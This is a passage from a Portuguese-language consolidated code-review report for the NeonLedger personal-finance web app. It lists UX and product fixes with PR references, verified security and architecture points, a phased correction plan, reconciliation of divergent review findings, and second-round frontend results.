- **Onde:** `fin/module-config.tsx:562, 679` (`formDescription` "rateio e parcelamento coerentes com o backend", nunca exibido); `fin/FinancialAccountFormPage.tsx:133` (toggle de reembolso só na criação, enquanto a edição usa `ReembolsoModal`/`reembolsos.criar` — dois caminhos com regras diferentes: conta vinculada 1:1 × grupo); `fin/MovimentacoesPage.tsx:367` ("Kept for CSV fallback"); `features/cadastros/module-config.tsx:255`; `features/relatorios/RelatoriosPage.tsx:91` (lista o filtro de responsável como compartilhado por 6 abas); `features/seguranca/ApiKeysPage.tsx:21-22, 39` e `ConfiguracaoLlmPage.tsx:73` (afirmam que a chave "some da memória" por um cleanup inócuo); `features/agente/WhatsappVinculoPage.tsx:223-225, 301` ("número da família" para um bridge único e global); `features/conciliacao/ConciliacaoFaturaPage.tsx:168` ("PDF de até 128 MB e 20 páginas" não validado no cliente); `components/quick-launch/QuickLaunchButton.tsx:486-489` (mapeamento pessoa/membro diferente do payload); `styles/theme.css:6,67` ("sem neon/glow") e `/index.html:19` ("NeonLedger Design System").
- **Correção:** corrigir ou remover junto com os itens relacionados.

### 3.12 Melhorias de produto / fluxo

Os itens PROD-02 a PROD-11 são as "Propostas de layout" do relatório `ui-base`; não tinham severidade na origem e vários dependem de achados acima (indicados em cada um).

#### PROD-01 — Realizar compra planejada não permite informar o valor real pago
**Severidade:** MÉDIO · **Status:** Corrigido no PR #522 (campo "Valor da compra" pré-preenchido com o valor planejado e obrigatório; a prévia de parcelas usa esse valor e o request envia `valorCompra`) · **Origem:** features-c
- **Onde:** `features/compras-planejadas/RealizarCompraPlanejadaPage.tsx:331-342, 621`; `backend:ComprasPlanejadasContracts.cs:60-70` (request sem campo de valor).
- **Problema:** a conta a pagar é gerada sempre com o `valorEstimado`.
- **Impacto:** planejou R$ 4.000, comprou por R$ 3.650 → lançamento sai com R$ 4.000 e precisa ser corrigido depois (ou na fatura, parcela por parcela).
- **Correção:** campo "Valor da compra" pré-preenchido com a estimativa, enviado no request (front + back); a prévia de parcelas passa a usar esse valor.

#### PROD-02 — Shell com variáveis de layout e largura máxima
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 e no PR #520 (`--header-h`, `--shell-header-h`, `--sidebar-w`, `--content-max-w`) · **Origem:** ui-base
- **Onde:** `layouts/NeonLedgerLayout.tsx`; `styles/theme.css`.
- **Problema/impacto:** alturas e larguras presumidas (UX-W-13); em monitores largos o conteúdo estica até a borda.
- **Correção:** `--header-h`, `--sidebar-w`, `--safe-top/bottom` em `:root`; header com altura fixa; `main` com `max-width` (ex.: 1560 px, valor já validado em `/docs/LAYOUT_LISTAS_ROLLBACK_2026_10_15.md`) centralizado.

#### PROD-03 — Header mais limpo com menu do avatar
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 (header com breadcrumb, lançar, notificações e menu do avatar com espaço, conta, tema e sair) · **Origem:** ui-base
- **Onde:** `layouts/NeonLedgerLayout.tsx:190-266`.
- **Correção:** logo + breadcrumb à esquerda; à direita "Lançar", sino de notificações (hoje só no menu "Conta") e menu do avatar com nome, espaço ativo, Espaços e Sair; remove o `Select` solto e o botão Sair vermelho permanente (UX-W-13, UX-W-33, UX-M-17).

#### PROD-04 — Sidebar com hierarquia, favoritos e menos itens
**Severidade:** BAIXO · **Status:** Corrigido no PR #517 e no PR #520 (favoritos com estrela, grupos neutros, ícones em todos os itens, Cadastros recolhido) · **Origem:** ui-base
- **Onde:** `layouts/NeonLedgerLayout.tsx`; `constants/navigation.ts`.
- **Correção:** títulos de grupo neutros; "Favoritos/Recentes" no topo; "Conta" (LLM, API keys) no menu do avatar; `aria-current`, `aria-expanded`, rótulos nos ícones quando recolhida (UX-W-16).

#### PROD-05 — Listagens: chips de filtros ativos, cabeçalho sticky, densidade e skeleton
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 (chips de filtros ativos, cabeçalho `sticky` quando a tabela cabe sem rolagem, skeleton na primeira carga) · **Origem:** ui-base
- **Onde:** `components/data/AppDataTable.tsx`; `components/layout/FilterCard.tsx`.
- **Correção:** chips dos filtros ativos + "Limpar"; cabeçalho da tabela `sticky`; densidade configurável (o `size` já existe na assinatura); skeleton na primeira carga e overlay nas seguintes; estado vazio com ação (UX-W-11, UX-W-14, UX-W-18).

#### PROD-06 — `FormField` único e alturas de controle padronizadas
**Severidade:** BAIXO · **Status:** Parcial (PR #521: alturas por token — 52 px em formulários e 44 px em filtros. A migração dos formulários restantes para `FormField` acompanha A11Y-02) · **Origem:** ui-base
- **Onde:** `components/forms/FormPrimitives.tsx`.
- **Correção:** `FormField` (label + controle + erro + hint, com `id` automático) no lugar dos `<div className="space-y-2"><label>` repetidos; uma altura por contexto (44 px filtros, 52 px formulários) (A11Y-02).

#### PROD-07 — Tema claro/escuro/sistema com alternância no menu do avatar
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 · **Origem:** ui-base
- **Onde:** `styles/theme.css`; `app/AppProviders.tsx:11`.
- **Correção:** depende de UX-W-03.

#### PROD-08 — Bottom nav de 5 posições com ação central
**Severidade:** BAIXO · **Status:** Corrigido no PR #520 (Início, Lançamentos, Lançar ao centro, Faturas e "Mais", que abre o drawer) · **Origem:** ui-base, telas
- **Onde:** `layouts/NeonLedgerLayout.tsx:391, 512-537`.
- **Correção:** Início · Lançamentos (Movimentações, com abas Pagar/Receber) · **＋ Lançar** (central, substitui o FAB) · Faturas · **Mais** (abre o drawer); rótulos em 11–12 px sem maiúsculas, `aria-current`, alvo ≥ 48 px; elimina o hambúrguer duplicado (UX-M-01, UX-M-02). O relatório `telas` sugere variante Home · Pagar · + Lançar · Receber/Cartões · Mais.

#### PROD-09 — Modais como sheets no mobile
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (lançamento rápido em tela cheia com tipo fixo e ajuste ao teclado via `visualViewport`) · **Origem:** ui-base
- **Onde:** `components/quick-launch/QuickLaunchButton.tsx`; `components/layout/FilterCard.tsx`.
- **Correção:** lançamento rápido em tela cheia com `dvh`, ações fixas acima do teclado (`visualViewport`), tipo (pagar/receber/transferir) como segmented control fixo; filtros em sheet com opções inline e contador no botão (UX-M-07, BUG-37, A11Y-04).

#### PROD-10 — Campos pensados para toque
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (data nativa em `pointer: coarse`; `ComboBox` em sheet no celular) · **Origem:** ui-base
- **Onde:** `components/forms/DateInput.tsx` (`inputMode="none"`); `components/forms/ComboBox.tsx`.
- **Correção:** considerar `<input type="date">` nativo em `pointer: coarse`; `ComboBox` com lista em sheet no mobile; `enterKeyHint`/`autoComplete` adequados (`inputMode="decimal"` já está correto em `CurrencyInput`).

#### PROD-11 — Cards de listagem no mobile: ordenar, menu de ações e "carregar mais"; offline e movimento reduzido
**Severidade:** BAIXO · **Status:** Corrigido no PR #521 (menu "⋯" quando o card tem mais de duas ações) · **Origem:** ui-base
- **Onde:** `components/data/AppDataTable.tsx:478-615`; `components/layout/ListPageShell.tsx:41`; `styles/theme.css:168-172`.
- **Correção:** "Ordenar por"; ações por swipe ou menu "⋯" em vez de 3–4 ícones de 28 px; "Carregar mais"/scroll infinito no lugar de Anterior/Próxima + seletor de tamanho; indicador "sem conexão" no shell; `overscroll-behavior-y: contain` no `body`; respeitar `prefers-reduced-motion` nas animações `animate-in` e no `blur` do fundo.

## 4. Verificado e OK

Pontos que os relatórios conferiram e consideraram corretos (manter):

**Segurança e sessão**
- Access token só em memória; refresh por cookie HttpOnly.
- Isolamento de cache por sessão/workspace (`session-query-cache`, `_sessionRevision` no axios); chaves de cache de relatórios incluem usuário/workspace.
- Chat do agente **sem XSS**: `react-markdown` v10 sem `rehype-raw`, URLs `javascript:` filtradas pelo `urlTransform` padrão; nenhum `dangerouslySetInnerHTML` nas features revisadas.
- Telas de API keys e LLM: segredos só em estado local, nada em `localStorage`/cache, confirmação em dois passos.
- CSP de produção sem `unsafe-eval` nem script inline; `npm audit --omit=dev` com 0 vulnerabilidades.
- Service worker sem cache de API (verificado no `sw.js` gerado: só precache + CacheFirst de Google Fonts).

**Lógica e dados**
- Listas financeiras com react-query e paginação server-side.
- Relatórios carregam sob demanda por aba (`reportNeedsSource`); `loadAllReportPages` recusa dados truncados; exportação bloqueada com fonte incompleta; filtros de relatório na URL.
- Conciliação de fatura: validação de consistência de paginação e centavos inteiros no rateio.
- `features/compras-planejadas/schemas.ts:24-25` e `features/pendencias/PendingCenterPage.tsx:10-13` já calculam "hoje" em data local.
- XLSX exportado com `inlineStr` (sem injeção de fórmula); `inputMode="decimal"` correto em `CurrencyInput`.

**Arquitetura**
- Todas as rotas lazy com retry de chunk.
- CRUDs de cadastro genéricos (`MasterDataListPage`/`MasterDataFormPage` + `module-config`); telas de pagar/receber compartilhadas via config.

**Base de UI e acessibilidade**
- `AppDataTable` com cards no mobile por `mobileRole` e container queries; nenhuma tabela com rolagem horizontal nas capturas.
- `Button`, `ConfirmDialog` (focus trap, Esc, restauração de foco), `QuickAddModal` (focus trap/Escape/aria), `NotificationCenter` (regiões live), skip-link "Pular para o conteúdo principal", safe-area no viewport.
- Quase nenhum overflow horizontal: 1 caso em 98 capturas (UX-M-11).

**Telas (manter como estão)**
- Modais como bottom-sheet no mobile (`x-modal-liquidar-mobile.png`) e filtros em sheet com "Aplicar filtros" fixo (`x-filtros-abertos-mobile.png`).
- Tabelas viram cards no mobile com data em destaque (`a-contas-pagar-mobile-full.png`).
- Validação inline com mensagem sob o campo (`x-form-validacao-mobile.png`).
- Barra fixa "Valor líquido + Confirmar" no formulário mobile.
- Sidebar recolhível no desktop (`x-sidebar-colapsada-desktop.png`).
- Formulário de conta em coluna única e legível no mobile (`a-contas-pagar-novo-mobile-full.png`).

## 5. Plano de correção em ondas

### Onda 1 — Segurança e bugs que causam dado errado
- **Dado gravado errado sem erro:** API-01, API-02, API-03, BUG-01, BUG-12, BUG-13, BUG-14, BUG-38, BUG-33, BUG-40, BUG-05, BUG-29, BUG-04, BUG-45.
- **Segurança e sessão:** SEG-01, SEG-02, SEG-03, SEG-04, ARQ-01 (com API-12), BUG-07, BUG-36.
- **Números errados em tela/relatório:** API-04, BUG-10, BUG-11, BUG-22, BUG-23, BUG-24, BUG-17, BUG-20.
- **Ações financeiras sem proteção:** BUG-06, BUG-19, BUG-02, BUG-03, BUG-32, API-07.
- Reescrever junto os testes que fixam o comportamento errado (TST-01) para cada item corrigido.

### Onda 2 — Integração e lógica
- **Contratos e erros:** API-06, API-08, API-09, API-11, API-13, API-05, API-10, API-14 (os três últimos no backend), PROD-01.
- **Lógica restante:** BUG-08, BUG-09, BUG-15, BUG-16, BUG-18, BUG-21, BUG-25, BUG-26, BUG-27, BUG-28, BUG-30, BUG-31, BUG-34, BUG-35, BUG-37, BUG-39, BUG-41, BUG-42, BUG-43, BUG-44, BUG-46, BUG-47, BUG-48, BUG-49, BUG-50.
- **Arquitetura que destrava as correções:** ARQ-02, ARQ-03, ARQ-04, CC-01, CC-02, CC-07.
- **Segurança de menor urgência:** SEG-05, SEG-06, SEG-07, SEG-08, SEG-09.
- **Performance:** PERF-01, PERF-02, PERF-03, PERF-04, PERF-05, PERF-06, PERF-08, PERF-09.

### Onda 3 — Layout e UX (web + mobile/PWA) e acessibilidade
- **Shell mobile/PWA:** UX-M-01, UX-M-02, UX-M-04, UX-M-05, UX-M-06, UX-M-07, UX-M-08, UX-M-12, UX-M-13, UX-M-17, PROD-08, PROD-09, PERF-07.
- **Base de CSS e tema:** UX-W-04, UX-W-15, UX-W-03, UX-W-13, UX-W-16, PROD-02, PROD-03, PROD-04, PROD-07.
- **Telas web:** UX-W-01, UX-W-02, UX-W-05, UX-W-06, UX-W-07, UX-W-08, UX-W-09, UX-W-10, UX-W-11, UX-W-12, UX-W-14, UX-W-17, UX-W-18, UX-W-19, UX-W-20, UX-W-21, UX-W-22, UX-W-23, UX-W-24, UX-W-25, UX-W-26, UX-W-27, UX-W-28, UX-W-29, UX-W-30, UX-W-31, UX-W-32, UX-W-33, UX-W-34, PROD-05, PROD-06.
- **Telas mobile:** UX-M-03, UX-M-09, UX-M-10, UX-M-11, UX-M-14, UX-M-15, UX-M-16, UX-M-18, PROD-10, PROD-11.
- **Acessibilidade:** A11Y-01, A11Y-02, A11Y-03, A11Y-04, A11Y-05, A11Y-06.

### Onda 4 — Limpeza e testes
- **CSS e código morto:** LMP-01, LMP-04, LMP-05, LMP-06, LMP-07, LMP-08, LMP-02, LMP-03, LMP-09, LMP-10.
- **Documentação:** LMP-11, LMP-12.
- **Clean code:** CC-03, CC-04, CC-05, CC-06, CC-08.
- **Testes e CI:** TST-02, TST-03, TST-04 e o E2E mobile de "lançar despesa" descrito em TST-01.

## 6. Rastreabilidade: fusões e divergências entre relatórios

### 6.1 Achados fundidos (mesmo problema em mais de um relatório)

| ID | O que foi fundido |
|---|---|
| SEG-01 | `features-c` (chat em `localStorage`, ALTO) + `core` (storage não escopado, incluindo filtros e visões salvas, MÉDIO) |
| SEG-03 | `core` (nonce + `state`, ALTO) + `features-c` (nonce, MÉDIO) |
| BUG-01 | "hoje" em UTC de `financeiro` (ALTO), `ui-base` (ALTO), `features-b` (MÉDIO) e parte (b) do achado de datas de `features-c` (MÉDIO); a parte (a) virou BUG-28 |
| BUG-08 | `ui-base` (PDF `noopener` + CSP, ALTO) + `core` (CSP bloqueia auto-print, MÉDIO) |
| BUG-16 | `financeiro` (link de recorrência, MÉDIO) + `features-b` (links de pessoa/agente e página órfã, BAIXO) |
| BUG-20 | `financeiro` (resumos da página atual) + parte de totais do achado de `features-c` |
| BUG-41 | `financeiro` + `features-b` (carga de opções/detalhe sem erro nem cancelamento) |
| BUG-43 | `features-b` (listagens truncadas, BAIXO) + listas de apoio do achado de `features-c` + `pageSize: 100` do lançamento rápido (`ui-base`) |
| BUG-44 | `features-b` (totais que misturam naturezas) + item (3) do achado de Agenda de `features-c` |
| API-06 | `financeiro` + `features-c` (uso de `error.message` em vez de `getApiErrorMessage`) |
| API-07 | `features-c` + `core` (timeout de 10 s) |
| PERF-02 | `financeiro` + `features-b` (requisição por tecla) |
| PERF-07 | `core` (precache/fontes) + `ui-base` (fontes duplicadas e ícones por ligadura) + parte do achado de PWA de `telas` |
| UX-W-04 | `ui-base` (CSS fora de layer, MÉDIO) + `telas` (`safe-pb`/`safe-px`, BAIXO) |
| UX-W-05 | `features-b` (erro como vazio) + `telas` (erro de rede mostra zeros) + item (1) do achado de Agenda de `features-c` |
| UX-W-16 | `telas` (sidebar toda verde, ícones faltando) + trechos de `ui-base` (ícones fora de sincronia; sidebar no achado de contraste) |
| UX-W-17 | `telas` (vocabulário visual, MÉDIO) + `features-c` (inconsistência visual, BAIXO) + trechos de `financeiro` e `features-b` |
| UX-W-19 | `telas` (MÉDIO) + trecho de `financeiro` ("Passo 4" repetido, BAIXO) |
| UX-W-27 | textos/acentuação/enums/formatos de `features-b`, `telas`, `core`, `financeiro`, `features-c` e `ui-base` |
| UX-W-28 | `features-c` (textos incorretos) + texto do 404 (`core`, `telas`) |
| UX-W-30 | `ui-base` (`ErrorBoundary`) + `core` (`RouteErrorPage`) |
| UX-M-02 | `telas` (ALTO) + `ui-base` (MÉDIO) — bottom nav |
| UX-M-04 | `telas` (ALTO) + alvos pequenos de `ui-base` e `financeiro` |
| UX-M-05 | `features-b` (quick-add, ALTO) + `features-c` (plano, MÉDIO) + `ConfirmDialog` sem `max-height` (`ui-base`) |
| UX-M-06 | `ui-base` (safe-area superior, ALTO) + barra fixa sem safe-area inferior (`financeiro`) |
| UX-M-07 | `telas` (rodapé do modal fora da vista) + `ui-base` (`100vh` nos modais) |
| UX-M-08 | `telas` + proposta web 4 de `ui-base` (eyebrow fixo) |
| UX-M-09 | `telas` (layout do chat, MÉDIO) + `features-c` (tabelas estouram o balão, BAIXO) |
| UX-M-11 | `telas` + item (2) do achado de Agenda de `features-c` |
| UX-M-12 | `telas` (MÉDIO) + `core` (BAIXO) + proposta PWA 6 de `ui-base` |
| UX-M-16 | `telas` (cards do extrato) + trecho de `financeiro` ("Detalhar" oculto no mobile) |
| A11Y-01 | `financeiro` (modais) + modais de planos/investimentos (`features-c`) + diálogo de duplicidade (`features-b`) |
| A11Y-02 | `financeiro` (labels/controles) + `features-b` (labels dos quick-adds e relatórios) + `ui-base` (lançamento rápido, `FilterField`) |
| A11Y-05 | `ui-base` (contraste) + `telas` (tipografia de 10 px) |
| CC-03 | `ui-base` (API inconsistente) + badges/cards duplicados de `financeiro` |
| CC-07 | campo monetário e `MultiSelectFilter` de `financeiro`, `features-c` e `ui-base` |
| CC-08 | `telas` (avisos do antd) + `features-c` (`direction` + `orientation`) |
| TST-01 | `financeiro` + `ui-base` + "testes frágeis" de `features-b` |
| LMP-01 | achado ALTO de `ui-base` + sua lista de limpeza de `theme.css` |
| LMP-02 | `core` (achado) + notas de `features-c` e `telas` sobre `public/sw.js` |
| LMP-09 | `coverage_stderr.txt` citado por `core`, `ui-base` e `telas` |
| LMP-10 | BOMs citados por `features-b`, `features-c`, `ui-base` e `core` |

Achados da origem que foram **divididos** entre itens: `financeiro` "Responsividade e consistência visual" (UX-M-04, UX-M-06, UX-M-16, UX-M-18, UX-W-17, UX-W-19, UX-W-27, UX-W-34, CC-03, CC-07); `financeiro` "Acessibilidade dos modais e campos" (A11Y-01, A11Y-02); `features-b` "Botão salvar desabilitado; rótulos sem associação" (UX-W-09, A11Y-02); `features-c` "Agenda" (UX-W-05, UX-M-11, BUG-44); `features-c` "Totais só da primeira página / listas truncadas" (BUG-20, BUG-43); `features-c` "Datas deslocadas" (BUG-01, BUG-28); `ui-base` "Modais e alvos de toque" (UX-M-04, UX-M-05, UX-M-07); `ui-base` "Bottom nav / ícones" (UX-M-02, UX-W-16); `core` "Duplicações e sobras" (CC-05, UX-W-27, UX-W-28, UX-W-30, LMP-10).

### 6.2 Divergências entre relatórios

- **C-01 — Mapeamento pagador/recebedor do formulário completo de contas a receber.** `ui-base` afirma que o formulário completo faz `pessoaId = pagadorId` e `membroId = recebedorId` (`FAF/useFinancialAccountForm.ts:288-289`) e o usa como referência para corrigir o lançamento rápido (API-03). `financeiro` afirma que `toFormValues` preenche os dois campos com o mesmo `pagadorId` e que `RecebedorId` nunca é enviado (BUG-12). Conferir o código antes de corrigir os dois itens. **Resolvida:** os dois lados foram alinhados — em contas a receber, campo Recebedor → `recebedorId` e pagador(es) → `pagadorId`/`pagadoresAdicionaisIds` (API-03 no #505, BUG-12 no #510).
- **C-02 — `public/sw.js` no build.** `telas` declara não ter confirmado qual `sw.js` prevalece em `dist/`; `core` gerou o build e confirmou que o do Workbox sobrescreve. Prevalece a verificação de `core` (LMP-02).
- **C-03 — "Botões de ícone têm `aria-label`".** `telas` lista isso entre os pontos que funcionam bem; `ui-base`, `features-b` e `features-c` apontam vários botões de ícone sem `aria-label` (fechar do drawer e do sheet, "…" da agenda do dashboard, botões do chat, pickers de cor/ícone). A afirmação de `telas` vale só para parte dos botões.
- **C-04 — Modais no mobile.** `telas` elogia os modais em bottom-sheet (viu o de liquidação); `features-b` e `features-c` concluem pelas classes CSS que os modais de quick-add e de plano não rolam em telas pequenas (UX-M-05). Não são os mesmos modais, e os de UX-M-05 não foram testados em dispositivo.
- **C-05 — "Nenhuma tabela com rolagem horizontal".** Afirmação de `telas` sobre as rotas capturadas; `features-c` aponta a tabela de revisão de importação WhatsApp com 1.866 px (UX-W-23), tela que `telas` não avaliou.
- **C-06 — Altura do header.** `telas` trata o header como 72 px; `ui-base` estima, pelas classes, que no desktop ele passa de 72 px e cobre o topo da sidebar (não medido em navegador) (UX-W-13).
- **C-07 — Menu lateral.** `telas` descreve "26 itens em lista plana"; `ui-base` descreve "26 itens em 6 grupos".
- **C-08 — Severidades diferentes para o mesmo problema** (adotada a maior): nonce do login (ALTO × MÉDIO); storage do chat (ALTO × MÉDIO); "hoje" em UTC (ALTO × MÉDIO); PDF/CSP (ALTO × MÉDIO); bottom nav (ALTO × MÉDIO); `safe-px`/`safe-pb` (MÉDIO × BAIXO); rotas inexistentes (MÉDIO × BAIXO); "Passo 4" (MÉDIO × BAIXO); inconsistência visual (MÉDIO × BAIXO); instalabilidade PWA (MÉDIO × BAIXO); chat no mobile (MÉDIO × BAIXO); modais que não rolam (ALTO × MÉDIO).
- **C-09 — Números de linha ligeiramente diferentes para o mesmo trecho** de `layouts/NeonLedgerLayout.tsx` (`selectedKey` em `:93-101` × `:94-102`; `main` em `:371` × `:370`; "Espaco ativo atualizado" em `:171` × `:167`; "Espacos" em `:239/:242` × `:241`) e de `QuickLaunchButton.tsx` (modal em `:787-794` × `:794-796`). Os itens citam o intervalo que cobre ambos; conferir ao corrigir.
- **C-10 — Contagem de rótulos pequenos.** `telas` conta 131 ocorrências de `text-[10px]` em `src/**/*.tsx`; `ui-base` conta 168 de `text-[9px|10px|11px]`. São recortes diferentes, não conflitantes (A11Y-05).

---

## 7. Rodada 2 — Frontend

Segunda rodada de revisão (base `a4595c1`), tratada na branch de correções da rodada 2 do frontend. Fora do escopo desta branch, por estarem em retrabalho paralelo: importação de fatura (`ImportarFatura*`, `useImportarFatura.tsx`, `FaturasPage.tsx`, `FaturaDetailPage.tsx`) e conciliação (`src/features/conciliacao/**`).

Legenda: **corrigido** (defeito resolvido, com teste quando muda comportamento), **implementado** (sugestão entregue), **parcial**, **pendente** (com o motivo), **não confirmado**.

### 7.1 Resultado das verificações locais

| Verificação | Resultado |
|---|---|
| `npm run lint` | 0 erros, 10 avisos (mesmos tipos de aviso da base) |
| `npm run contracts:check` | ok |
| `npm run typecheck` | ok |
| `npm run security:audit` | ok |
| `npm run coverage` | 235 arquivos, todos os testes passam; statements 87,3 %, branches 82,5 %, functions 84,1 %, lines 89,6 % (mínimo 80 %) |
| `npm run build` + `npm run pwa:check` + `npm run bundle:check` | ok |
| `E2E_PREVIEW=1 playwright test` | 16 de 16 (desktop, mobile e build de produção) |

JavaScript inicial (scripts e modulepreloads de `index.html`): de **827,7 kB (267,7 kB gzip, 13 arquivos)** para **412,0 kB (133,7 kB gzip, 5 arquivos)**. O limite passou a ser verificado no CI por `npm run bundle:check` (480 kB / 160 kB gzip).

### 7.2 Achados R2-FE-01 a R2-FE-32

| Item | Assunto | Status | Observação |
|---|---|---|---|
| R2-FE-01 | Ação da linha também navegava para o detalhe | corrigido | Célula de ações não propaga clique/teclado; teste em `AppDataTable.test.tsx`. |
| R2-FE-02 | Criar/editar/liquidar não invalidava o cache | corrigido | `useInvalidateFinanceiro` usado no lançamento rápido, formulário, lista, compras planejadas e reembolso. |
| R2-FE-03 | Exportação com filtros diferentes da lista | corrigido | Exporta com os mesmos filtros resolvidos da listagem. |
| R2-FE-04 | Paginar apagava a ordenação | corrigido | Ordenação controlada alterna asc/desc e é preservada. |
| R2-FE-05 | "Carregar mais" no celular | corrigido | Páginas anteriores continuam acessíveis e atualizadas. |
| R2-FE-06 | Bundle inicial pesado | corrigido | Rotas e antd sob demanda; orçamento no CI (`scripts/check-bundle-budget.mjs`). |
| R2-FE-07 | Toasts de erro repetidos | corrigido | Deduplicação por 5 s cobre também a nova tentativa automática. |
| R2-FE-08 | Dados não atualizavam ao voltar ao app | corrigido | `refetchOnWindowFocus` e indicador "Atualizado há X" com botão de atualizar no dashboard. |
| R2-FE-09 | IA pedida em toda abertura do dashboard | corrigido | Só consulta quando a seção entra na tela; cache de 6 h por mês. |
| R2-FE-10 | Formulários perdiam dados ao sair | corrigido | `useUnsavedChangesGuard` nos formulários de conta, cadastros e compras planejadas. |
| R2-FE-11 | Foco e teclado do lançamento rápido | corrigido | Foco inicial corrigido e envio por Ctrl/Cmd+Enter. |
| R2-FE-12 | Esc em modal filho fechava o pai | corrigido | Pilha de modais: só o do topo reage. |
| R2-FE-13 | Pessoas buscadas quatro vezes | corrigido | Opções compartilhadas por cache e invalidadas ao cadastrar. |
| R2-FE-14 | Mesma chave de cache para consultas diferentes | corrigido | Chaves distintas e `useCadastroOptions`. |
| R2-FE-15 | Sem indicação ao trocar de rota | corrigido | Esqueleto de rota e pré-carregamento no hover/toque do menu. |
| R2-FE-16 | Rolagem e título não acompanhavam a navegação | corrigido | `ScrollRestoration`, `document.title` e foco no título da página. |
| R2-FE-17 | Visões salvas | corrigido | Carregamento substitui os filtros; exclusão acessível no toque; HTML válido. |
| R2-FE-18 | `AttachmentsSection` sem uso | corrigido | Removido com o teste. |
| R2-FE-19 | `anexosApi.baixar` | corrigido | Usa `downloadBlob`. |
| R2-FE-20 | Onboarding consultava para sempre | corrigido | Marca de conclusão por usuário e espaço. |
| R2-FE-21 | Chat reprocessava mensagens | corrigido | Itens memorizados, histórico limitado a 50 e validação do tamanho de anexos. |
| R2-FE-22 | Login perdia a query do destino | corrigido | Destino completo preservado; quem já está autenticado é redirecionado. |
| R2-FE-23 | "Sair" esperava a rede | corrigido | Saída imediata; confirmação do servidor em segundo plano. |
| R2-FE-24 | Clique na notificação push | corrigido | `push-handler.js` reescrito, com teste. |
| R2-FE-25 | "Mês atual" de seis jeitos | corrigido | `currentMonthIso`/`monthRange` no fuso de Brasília. |
| R2-FE-26 | Quatro "buscar todas as páginas" sequenciais | corrigido | `fetchPageRange` com 4 páginas em paralelo; aviso quando a exportação é limitada. |
| R2-FE-27 | PDF do dashboard com zeros | corrigido | Exportação desabilitada sem dados. |
| R2-FE-28 | Data futura na liquidação sem mensagem | corrigido | Mensagem explicando a recusa, inclusive ao digitar. |
| R2-FE-29 | Fontes com `no-cache` | corrigido | Cache de 30 dias com `stale-while-revalidate` (os arquivos não têm hash no nome, por isso não `immutable`). |
| R2-FE-30 | Tela em branco e tema errado no início | corrigido | `public/theme-init.js`, CSS crítico e esqueleto estático em `index.html`. |
| R2-FE-31 | Segurança e higiene | parcial | Feito: COOP `same-origin`, avatar com `referrerPolicy` e fallback, histórico do chat limitado. Mantido: cabeçalho `X-Debug-User` (só tem efeito no modo de desenvolvimento, que depende dele). |
| R2-FE-32 | Lacunas de teste | parcial | Novos testes para os itens acima, `UserMenu`, visões salvas e `route-definitions`. Pendente: e2e do fluxo criar conta → lista → liquidar → saldo (os e2e usam API simulada; exige simulação com estado). |

### 7.3 Sugestões S1 a S13

| Item | Assunto | Status | Observação |
|---|---|---|---|
| S1 | Lembrar últimos valores no lançamento rápido | implementado | Por usuário, espaço e tipo. |
| S2 | Sugerir categoria/recebedor pela descrição | pendente | Depende de consulta por descrição com custo por tecla; precisa de endpoint de sugestão dedicado para não multiplicar chamadas. |
| S3 | Liquidação em lote | implementado (etapa 2) | Seleção múltipla na tabela e nos cards, barra "Liquidar selecionadas" e resultado por conta com `liquidar-lote`. Ver 9.4. |
| S4 | Liquidar em um toque com "Desfazer" | parcial (etapa 2) | A última conta bancária e forma usadas são lembradas e a data já vem como hoje. O "Desfazer" automático não foi feito: o estorno continua sendo uma ação explícita. |
| S5 | Atalhos de teclado | implementado | `N`, `/`, `?`, `G`+`D/P/R/E/F`, Ctrl/Cmd+K; ajuda no menu do usuário ("Atalhos de teclado"). |
| S6 | "Salvar e lançar outro" | implementado | Foco volta à descrição; campos mantidos não contam como alteração. |
| S7 | Chips de período e status | pendente | Mexe no layout do cartão de filtros de várias listas; fica para uma rodada de UX. |
| S8 | Mês e contas do dashboard na URL | implementado | `?mes=` e `?contas=`. |
| S9 | Visões salvas em todas as listas | pendente | `FaturasPage` está em retrabalho paralelo; fazer depois dele. |
| S10 | Sino com contador | pendente | Precisa de painel novo e de definição de quais pendências contar. |
| S11 | Duplicar lançamento | implementado | Ação "Duplicar" na lista abre o lançamento rápido preenchido. |
| S12 | Instalar app e uso offline | implementado | "Instalar app" no menu; lançamento rápido bloqueado offline com explicação. |
| S13 | Atalhos do manifesto | implementado | `/dashboard?lancar=pagar` e `?lancar=receber`. |

### 7.4 Achados R2-FE-40 a R2-FE-61

| Item | Assunto | Status | Observação |
|---|---|---|---|
| R2-FE-40 | "Gerar reembolso" salvava a conta | corrigido | Confirmado por teste; modal em portal, sem propagar o submit, invalidando o cache. |
| R2-FE-41 | Compra no cartão travada por campo oculto | corrigido | Confirmado por teste; regra emissão × vencimento não vale com cartão. |
| R2-FE-42 | Erros de validação invisíveis | corrigido | Mensagem junto do campo (categoria, rateio, valor) e resumo de validação com foco. |
| R2-FE-43 | Push sobrevivia ao logout | corrigido | O logout remove o dispositivo no servidor (`remover-dispositivo`) e cancela a inscrição no navegador. Ver 9.5. |
| R2-FE-44 | Inadimplência só do mês | corrigido | Consulta sem data inicial; a API aceita (filtro opcional). |
| R2-FE-45 | Divisão entre 3+ responsáveis | corrigido | Valores digitados ficam travados; "Dividir igualmente" desfaz. |
| R2-FE-46 | Data da compra = data desejada | corrigido | Padrão hoje; data desejada aparece como referência. |
| R2-FE-47 | CurrencyInput | corrigido | Arredonda a 2 casas; saldo inicial aceita negativo (o domínio não restringe); data do saldo nasce hoje. |
| R2-FE-48 | Edições após falha de upload | não confirmado | Depois que o registro é criado os campos ficam bloqueados (`fieldset disabled`), então não há edição a perder. |
| R2-FE-49 | DateInput | corrigido | Fecha ao perder o foco; recusa ano < 1900 e data fora de min/max; botões de 44 px. Navegação por setas na grade entregue na etapa 2 (9.9). |
| R2-FE-50 | Efeitos sobrescrevem escolhas em prazos | pendente | Baixa; exige marcar campos "tocados" em um trecho com muitas regras encadeadas. |
| R2-FE-51 | Categoria padrão não podia ser limpa | parcial | Padrão aplicado só na troca de pessoa. Pendente: sugestão por IA continua com espera de 800 ms. |
| R2-FE-52 | Textos e alvos do resumo lateral | corrigido | Acentos, "recebimento" em contas a receber, rótulos e 44 px no rateio. Pendente: cancelar reembolso sem recarregar. |
| R2-FE-53 | Mensagens do zod em inglês | corrigido | Mensagens explícitas em português. |
